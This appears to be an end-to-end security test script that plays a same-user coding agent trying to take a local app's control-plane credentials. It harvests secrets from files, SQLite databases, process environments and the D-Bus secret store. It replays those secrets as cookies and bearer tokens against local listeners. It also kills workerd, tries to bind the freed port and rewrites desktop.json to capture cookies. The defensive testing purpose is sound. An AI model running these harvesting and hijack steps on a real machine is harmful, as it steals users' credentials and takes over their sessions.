// The same-user agent of e2e-m5.1 scenario A (docs/M5.1-PLAN.md §6). It runs as the app's OS user
// with an empty environment and tries, the way a coding agent on this machine could, to obtain a
// credential that creates, messages, stops, kills, approves or pairs: from every readable file,
// SQLite value, process environment and command line, from the secret store over every D-Bus
// address it can find, and from every local listener. It writes what it found to --out as JSON.
//
//   node agent-probe.mjs --out <file> --roots <dir,...> --cp-port <n> [--skip <port=label,...>]
//     [--hijack <port>] [--data <app-data dir>] [--identifier <product identifier>]
import { execFileSync, spawnSync } from "node:child_process";
import { createHash } from "node:crypto";
import { readFileSync, readdirSync, readlinkSync, statSync, writeFileSync, lstatSync } from "node:fs";
import http from "node:http";
import net from "node:net";
import { join } from "node:path";
import { DatabaseSync } from "node:sqlite";
import { parseArgs } from "node:util";

const { values: opt } = parseArgs({
  options: {
    out: { type: "string" },
    roots: { type: "string" },
    "cp-port": { type: "string" },
    skip: { type: "string", default: "" },
    hijack: { type: "string" },
    data: { type: "string" },
    identifier: { type: "string" },
  },
});
const CP_PORT = Number(opt["cp-port"]);
const SKIP = new Map(opt.skip.split(",").filter(Boolean).map((s) => [Number(s.split("=")[0]), s.split("=")[1]]));
const MAX_FILE = 64e6;
const FAKE = "01JC2G7Q8M3X9K4T5V6W7Y8Z9B";
const uid = process.getuid();
const report = { candidates: 0, files: 0, files_too_big: [], unreadable: 0, sqlite_files: 0, labelled: {}, bus_addresses: [], secret_items: [], product_items: 0, listeners: { tcp: [], unix: [] }, targets: [], unanswered: 0, unanswered_first: [], unsendable: 0, skipped: [], other_users: [], authenticated: [], route_results: [], token_results: [], proxy: [], obtained: false, why: [] };

// ---------- 1. candidates ----------

const candidates = new Set();
const RUN = /[A-Za-z0-9_-]{20,}/g;
const HEX = /[0-9a-fA-F]{32,}/g;
const add = (s) => {
  if (s && s.length >= 20 && s.length <= 512) candidates.add(s);
};
function harvest(text) {
  for (const m of text.matchAll(RUN)) add(m[0]);
  for (const m of text.matchAll(HEX)) add(m[0]);
}
function harvestCookies(text) {
  for (const line of text.split("\n")) {
    const f = line.split("\t");
    if (f.length === 7) add(f[6].trim());
    const m = /alethio_device=([^;\s]+)/.exec(line);
    if (m) add(m[1]);
  }
}
function sqliteValues(file) {
  let db;
  try {
    db = new DatabaseSync(file, { readOnly: true });
    report.sqlite_files++;
    for (const { name } of db.prepare("SELECT name FROM sqlite_master WHERE type = 'table'").all()) {
      for (const row of db.prepare(`SELECT * FROM "${name.replaceAll('"', '""')}"`).iterate()) {
        for (const v of Object.values(row)) {
          if (typeof v === "string") {
            add(v.trim());
            harvest(v);
          } else if (v instanceof Uint8Array) harvest(Buffer.from(v).toString("latin1"));
        }
      }
    }
  } catch {
  } finally {
    try {
      db?.close();
    } catch {}
  }
}
function walk(p) {
  let st;
  try {
    st = lstatSync(p);
  } catch {
    report.unreadable++;
    return;
  }
  if (st.isSymbolicLink()) return;
  if (st.isDirectory()) {
    let entries;
    try {
      entries = readdirSync(p);
    } catch {
      report.unreadable++;
      return;
    }
    for (const n of entries) walk(join(p, n));
    return;
  }
  if (!st.isFile()) return;
  if (st.size > MAX_FILE) {
    report.files_too_big.push(p);
    return;
  }
  let buf;
  try {
    buf = readFileSync(p);
  } catch {
    report.unreadable++;
    return;
  }
  report.files++;
  const text = buf.toString("latin1");
  // The headless shell's viewer credential (M5.1 §1.4): found by walking, named so the e2e can follow it.
  if (opt.data && p === join(opt.data, "run/viewer.cred")) (report.labelled.viewer ??= new Set()).add(text.trim());
  harvest(text);
  if (/cookie/i.test(p)) harvestCookies(text);
  if (text.startsWith("SQLite format 3\0")) sqliteValues(p);
}
const pids = () => readdirSync("/proc").filter((d) => /^\d+$/.test(d)).map(Number);
const readProc = (pid, f) => {
  try {
    return readFileSync(`/proc/${pid}/${f}`, "utf8");
  } catch {
    return null;
  }
};
const envOf = (pid) => (readProc(pid, "environ") ?? "").split("\0").filter(Boolean);
function collect() {
  for (const r of opt.roots.split(",")) walk(r);
  for (const pid of pids()) {
    const env = envOf(pid);
    for (const e of env) {
      const v = e.slice(e.indexOf("=") + 1);
      add(v);
      harvest(v);
      const k = e.slice(0, e.indexOf("="));
      if (k === "ANTHROPIC_AUTH_TOKEN" || k === "ALETHIO_GATEWAY_TOKEN") (report.labelled.gateway ??= new Set()).add(v);
    }
    for (const a of (readProc(pid, "cmdline") ?? "").split("\0")) {
      add(a);
      harvest(a);
    }
  }
  if (opt.data) {
    try {
      const db = new DatabaseSync(join(opt.data, "node/node.sqlite"), { readOnly: true });
      const t = db.prepare("SELECT value FROM identity WHERE key = 'token'").get();
      if (t) report.labelled.node = new Set([t.value]);
      db.close();
    } catch {}
  }
  // One token serves a session's gateway calls and its MCP server (apps/node/src/launch.rs).
  if (report.labelled.gateway) report.labelled.session = new Set(report.labelled.gateway);
  report.candidates = candidates.size;
}

// ---------- 2. the secret store over D-Bus ----------

function gdbus(addr, ...args) {
  const r = spawnSync("gdbus", ["call", "--address", addr, "--dest", "org.freedesktop.secrets", ...args], { encoding: "utf8", timeout: 10_000 });
  return r.status === 0 ? r.stdout : null;
}
const paths = (out) => [...(out ?? "").matchAll(/objectpath '([^']+)'|'(\/org\/freedesktop\/secrets\/[^']+)'/g)].map((m) => m[1] ?? m[2]);
function readBus() {
  const addrs = new Set();
  for (const pid of pids()) for (const e of envOf(pid)) if (e.startsWith("DBUS_SESSION_BUS_ADDRESS=")) addrs.add(e.slice(25));
  const xdg = `/run/user/${uid}`;
  for (const dir of [xdg, ...opt.roots.split(",")]) {
    try {
      for (const n of readdirSync(dir)) if (n === "bus") addrs.add(`unix:path=${join(dir, n)}`);
    } catch {}
  }
  for (const pid of pids()) for (const e of envOf(pid)) if (e.startsWith("XDG_RUNTIME_DIR=")) addrs.add(`unix:path=${e.slice(16)}/bus`);
  for (const addr of addrs) {
    const cols = gdbus(addr, "--object-path", "/org/freedesktop/secrets", "--method", "org.freedesktop.DBus.Properties.Get", "org.freedesktop.Secret.Service", "Collections");
    report.bus_addresses.push({ addr, answered: cols !== null });
    for (const col of paths(cols)) {
      const items = gdbus(addr, "--object-path", col, "--method", "org.freedesktop.DBus.Properties.Get", "org.freedesktop.Secret.Collection", "Items");
      for (const item of paths(items).filter((p) => p !== col)) {
        const attrOut = gdbus(addr, "--object-path", item, "--method", "org.freedesktop.DBus.Properties.Get", "org.freedesktop.Secret.Item", "Attributes") ?? "";
        const attrs = Object.fromEntries([...attrOut.matchAll(/'([^']*)': '([^']*)'/g)].map((m) => [m[1], m[2]]));
        const product = Object.values(attrs).some((v) => opt.identifier && v.includes(opt.identifier));
        if (product) report.product_items++;
        const look = spawnSync("secret-tool", ["lookup", ...Object.entries(attrs).flat()], { encoding: "utf8", env: { DBUS_SESSION_BUS_ADDRESS: addr }, timeout: 10_000 });
        const secret = look.status === 0 ? look.stdout.trim() : null;
        if (secret) add(secret);
        report.secret_items.push({ addr, item, attrs, product, read: !!secret });
      }
    }
  }
}

// ---------- 3 and 4. listeners ----------

const hexIp = (h) => (h.length === 8 ? h.match(/../g).reverse().map((x) => parseInt(x, 16)).join(".") : h === "00000000000000000000000000000000" ? "::" : h === "00000000000000000000000001000000" ? "::1" : null);
function myInodes() {
  const out = new Map();
  for (const pid of pids()) {
    try {
      for (const fd of readdirSync(`/proc/${pid}/fd`)) {
        const m = /^socket:\[(\d+)\]$/.exec(readlinkSync(`/proc/${pid}/fd/${fd}`));
        if (m) out.set(m[1], pid);
      }
    } catch {}
  }
  return out;
}
function findListeners() {
  const mine = myInodes();
  const owner = (inode) => {
    const pid = mine.get(inode);
    return pid ? (readProc(pid, "comm") ?? "").trim() : null;
  };
  for (const f of ["tcp", "tcp6"]) {
    for (const l of (readProc("net", f) ?? "").split("\n").slice(1)) {
      const c = l.trim().split(/\s+/);
      if (c[3] !== "0A") continue;
      const [h, p] = c[1].split(":");
      const ip = hexIp(h);
      if (!ip) continue;
      const host = ip === "0.0.0.0" ? "127.0.0.1" : ip === "::" ? "::1" : ip;
      report.listeners.tcp.push({ host, port: parseInt(p, 16), inode: c[9], owner: owner(c[9]) });
    }
  }
  for (const l of (readProc("net", "unix") ?? "").split("\n").slice(1)) {
    const c = l.trim().split(/\s+/);
    if (c[3] === "00010000" && c[7]) report.listeners.unix.push({ path: c[7], inode: c[6], owner: owner(c[6]) });
  }
}

// ---------- 4 and 6. try each candidate and labelled token on each listener ----------

// Keep-alive: a connection per request runs out of ephemeral ports within one candidate loop on
// the LAN address (about 35 000 requests; TIME_WAIT ports are recycled only on loopback).
const agent = new http.Agent({ keepAlive: true, maxSockets: 16 });
/** One HTTP request to a listener (TCP host:port or an AF_UNIX socketPath). It always settles once. */
function request(target, { method = "GET", path = "/api/me", headers = {}, body, absolute = false, connect = false }) {
  return new Promise((resolve) => {
    let done = false;
    const settle = (v) => {
      if (done) return;
      done = true;
      clearTimeout(guard);
      resolve(v);
    };
    const guard = setTimeout(() => settle({ status: 0, body: "timeout" }), 9000);
    if (connect) {
      if (!target.port) return settle({ status: 0, body: "not tcp" });
      const sock = net.connect(target.port, target.host);
      sock.setTimeout(4000);
      sock.on("connect", () => sock.write(`CONNECT 127.0.0.1:${CP_PORT} HTTP/1.1\r\nHost: 127.0.0.1:${CP_PORT}\r\n\r\n`));
      let buf = "";
      sock.on("data", (d) => {
        buf += d;
        if (buf.includes("\r\n\r\n")) {
          sock.destroy();
          settle({ status: Number(/HTTP\/1\.\d (\d+)/.exec(buf)?.[1] ?? 0), body: buf });
        }
      });
      sock.on("timeout", () => (sock.destroy(), settle({ status: 0, body: "timeout" })));
      sock.on("close", () => settle({ status: 0, body: "closed" }));
      sock.on("error", (e) => settle({ status: 0, body: String(e.code ?? e.message) }));
      return;
    }
    const opts = target.socketPath
      ? { socketPath: target.socketPath, method, path, headers, agent }
      : { host: target.host, port: target.port, method, path: absolute ? `http://127.0.0.1:${CP_PORT}${path}` : path, headers, agent };
    let req;
    try {
      req = http.request(opts, (res) => {
        let text = "";
        res.on("data", (d) => (text += d));
        res.on("end", () => {
          let b = text;
          try {
            b = JSON.parse(text);
          } catch {}
          settle({ status: res.statusCode, body: b });
        });
        res.on("error", () => settle({ status: 0, body: "res error" }));
        res.on("aborted", () => settle({ status: 0, body: "aborted" }));
      });
    } catch (e) {
      return settle({ status: 0, body: String(e.code ?? e.message) });
    }
    req.setTimeout(6000, () => req.destroy());
    req.on("error", (e) => settle({ status: 0, body: String(e.code ?? e.message) }));
    req.on("close", () => settle({ status: 0, body: "closed" }));
    if (body !== undefined) req.write(body);
    req.end();
  });
}
const ORIGIN = `http://127.0.0.1:${CP_PORT}`;
// Routes that hand power on; a 400 means the credential was accepted and only the body was wrong.
const ACT_ROUTES = [
  ["POST", "/api/sessions", JSON.stringify({ malformed: true })],
  ["POST", `/api/sessions/${FAKE}/messages`, JSON.stringify({ malformed: true })],
  ["POST", `/api/sessions/${FAKE}/cancel`, JSON.stringify({ malformed: true })],
  ["POST", `/api/sessions/${FAKE}/approvals`, JSON.stringify({ malformed: true })],
  ["POST", `/api/trees/${FAKE}/kill`, JSON.stringify({ malformed: true })],
  ["POST", "/api/pair/codes", JSON.stringify({ malformed: true })],
];
/** Status 0 is no HTTP answer at all; the transport's reason is kept with the result. */
const noAnswer = (r) => (r.status === 0 ? { error: typeof r.body === "string" ? r.body : "no answer" } : {});
const where = (target) => target.socketPath ?? `${target.host}:${target.port}`;
/** Listeners that answered the first request with an HTTP status. */
const httpTargets = new Set();
/** A request to an HTTP listener that got no answer left that request untested; the e2e fails on any. */
function answered(target, r, route) {
  if (r.status === 0 && httpTargets.has(where(target)) && report.unanswered++ < 100) report.unanswered_first.push({ target: where(target), route, ...noAnswer(r) });
  return r;
}
// No HTTP answer is not an answer: a listener that is not HTTP, or refuses this user, accepted nothing.
const ACCEPTED = (status) => status > 0 && status !== 401 && status !== 403 && status !== 404 && status !== 405;
/** A credential value accepted by GET /api/me at `target`, or a labelled token, is exercised on every act route. */
async function tryCredential(target, value, { bearer = false, label = null } = {}) {
  const headers = { origin: ORIGIN, ...(bearer ? { authorization: `Bearer ${value}` } : { cookie: `alethio_device=${value}` }) };
  const me = answered(target, await request(target, { path: "/api/me", headers }), "GET /api/me");
  const authenticated = me.status === 200 && me.body?.kind;
  if (label) report.route_results.push({ target: target.socketPath ?? `${target.host}:${target.port}`, route: "/api/me", method: "GET", status: me.status, label, bearer, ...noAnswer(me) });
  if (!authenticated && !label) return;
  if (authenticated) report.authenticated.push({ target: target.socketPath ?? `${target.host}:${target.port}`, bearer, label, kind: me.body.kind, permissions: me.body.permissions });
  for (const [method, path, rbody] of ACT_ROUTES) {
    const r = answered(target, await request(target, { method, path, headers: { ...headers, "content-type": "application/json" }, body: rbody }), `${method} ${path}`);
    const entry = { target: target.socketPath ?? `${target.host}:${target.port}`, route: path, method, status: r.status, code: typeof r.body === "object" ? (r.body?.error ?? null) : null, label, bearer, ...noAnswer(r) };
    report.route_results.push(entry);
    if (ACCEPTED(r.status)) {
      report.obtained = true;
      report.why.push(`${method} ${path} answered ${r.status} to a ${bearer ? "bearer" : "cookie"}${label ? ` (${label})` : ""} on ${entry.target}`);
    }
  }
}
async function probeListeners() {
  const targets = [];
  for (const t of report.listeners.tcp) {
    if (SKIP.has(t.port)) {
      report.skipped.push({ port: t.port, label: SKIP.get(t.port) });
      continue;
    }
    if (t.port === Number(opt.hijack)) continue;
    targets.push({ host: t.host, port: t.port });
  }
  for (const u of report.listeners.unix) if (u.path.startsWith("/") && /sock|http|alethio/i.test(u.path)) targets.push({ socketPath: u.path });
  // A value no HTTP header can carry (from a cookie file's text column or a stored secret) is no credential.
  const values = [...candidates].filter((v) => !/[^\t\x20-\x7e\x80-\xff]/.test(v));
  report.unsendable = candidates.size - values.length;
  for (const target of targets) {
    // Does this listener answer /api/me at all? Skip the ones that are not the control plane for the cheap loop.
    const probe = await request(target, { path: "/api/me", headers: { origin: ORIGIN } });
    report.targets.push({ target: where(target), status: probe.status, ...noAnswer(probe) });
    if (probe.status > 0) httpTargets.add(where(target));
    const isCp = probe.status === 401 || probe.status === 200;
    if (isCp) for (const v of values) for (const bearer of [false, true]) await tryCredential(target, v, { bearer });
    // Every labelled token on every target, as cookie and as bearer.
    for (const [label, set] of Object.entries(report.labelled)) for (const v of set) for (const bearer of [false, true]) await tryCredential(target, v, { bearer, label });
    // The node's loopback: a labelled token on /mcp as a bearer.
    for (const [label, set] of Object.entries(report.labelled)) {
      for (const v of set) {
        const mcp = answered(target, await request(target, { method: "POST", path: "/mcp", headers: { authorization: `Bearer ${v}`, "content-type": "application/json" }, body: JSON.stringify({ jsonrpc: "2.0", id: 1, method: "tools/call", params: { name: "spawn", arguments: {} } }) }), "POST /mcp");
        report.token_results.push({ target: target.socketPath ?? `${target.host}:${target.port}`, label, route: "/mcp", status: mcp.status });
        if (ACCEPTED(mcp.status)) {
          report.obtained = true;
          report.why.push(`/mcp answered ${mcp.status} to the ${label} token on ${target.socketPath ?? `${target.host}:${target.port}`}`);
        }
      }
    }
    // An open forward proxy would answer an absolute-URI GET or a CONNECT to the control plane.
    const abs = await request(target, { path: "/api/me", absolute: true, headers: { origin: ORIGIN } });
    if (abs.status === 200 && abs.body?.kind) {
      report.obtained = true;
      report.why.push(`absolute-URI proxy request to ${target.host}:${target.port} returned a MeResponse`);
    }
    report.proxy.push({ target: target.socketPath ?? `${target.host}:${target.port}`, absolute: abs.status, connect: (await request(target, { connect: true })).status });
  }
}

// ---------- 5. port hijack ----------

/** Kill workerd, try to take its port, and catch the shell's traffic on another port named in desktop.json. */
async function hijack() {
  const out = { workerd_killed: [], binds: {}, desktop_json_port: null, connections: 0, cookie_headers: 0 };
  report.hijack = out;
  for (const d of readdirSync("/proc")) {
    if (!/^\d+$/.test(d)) continue;
    try {
      if (statSync(`/proc/${d}`).uid !== uid) continue;
      if (readFileSync(`/proc/${d}/cmdline`, "utf8").split("\0")[0].split("/").pop() !== "workerd") continue;
      process.kill(Number(d), "SIGKILL");
      out.workerd_killed.push(Number(d));
    } catch {}
  }
  // libuv sets SO_REUSEADDR on every TCP listener; the second bind adds SO_REUSEPORT.
  const bind = (extra) =>
    new Promise((resolve) => {
      const srv = net.createServer();
      srv.once("error", (e) => resolve(e.code ?? String(e)));
      srv.listen({ host: "127.0.0.1", port: CP_PORT, ...extra }, () => srv.close(() => resolve("bound")));
    });
  out.binds.reuseaddr = await bind({});
  out.binds.reuseport = await bind({ reusePort: true });
  for (const [k, v] of Object.entries(out.binds)) {
    if (v === "bound") {
      report.obtained = true;
      report.why.push(`the control plane's port ${CP_PORT} could be bound (${k}) after workerd was killed`);
    }
  }
  const server = net.createServer((sock) => {
    out.connections++;
    let head = "";
    sock.on("data", (d) => {
      head += d.toString("latin1");
      if (/\r\ncookie:/i.test(head)) out.cookie_headers++;
      if (head.includes("\r\n\r\n")) sock.destroy();
    });
    sock.on("error", () => {});
  });
  await new Promise((resolve) => server.listen(Number(opt.hijack), "127.0.0.1", resolve));
  const file = join(opt.data, "desktop.json");
  try {
    const j = JSON.parse(readFileSync(file, "utf8"));
    out.desktop_json_port = j.port;
    writeFileSync(file, JSON.stringify({ ...j, port: Number(opt.hijack) }, null, 2));
  } catch (e) {
    out.desktop_json_error = String(e.code ?? e.message);
  }
  await new Promise((resolve) => setTimeout(resolve, 10_000));
  await new Promise((resolve) => server.close(resolve));
  if (out.cookie_headers > 0) {
    report.obtained = true;
    report.why.push(`the hijack listener on ${opt.hijack} received ${out.cookie_headers} request(s) with a Cookie header`);
  }
}

// ---------- run ----------

collect();
readBus();
findListeners();
await probeListeners();
if (opt.hijack && opt.data) await hijack();
// The report names each labelled token by its SHA-256 only: no credential value is written to a file.
const sha256 = (v) => createHash("sha256").update(v).digest("hex");
report.labelled = Object.fromEntries(Object.entries(report.labelled).map(([k, v]) => [k, [...v].map(sha256)]));
agent.destroy();
writeFileSync(opt.out, JSON.stringify(report, null, 1));
console.log(`agent-probe obtained=${report.obtained} candidates=${report.candidates} tcp=${report.listeners.tcp.length} unix=${report.listeners.unix.length} bus=${report.bus_addresses.length} product_items=${report.product_items} authenticated=${report.authenticated.length}`);
process.exit(0);

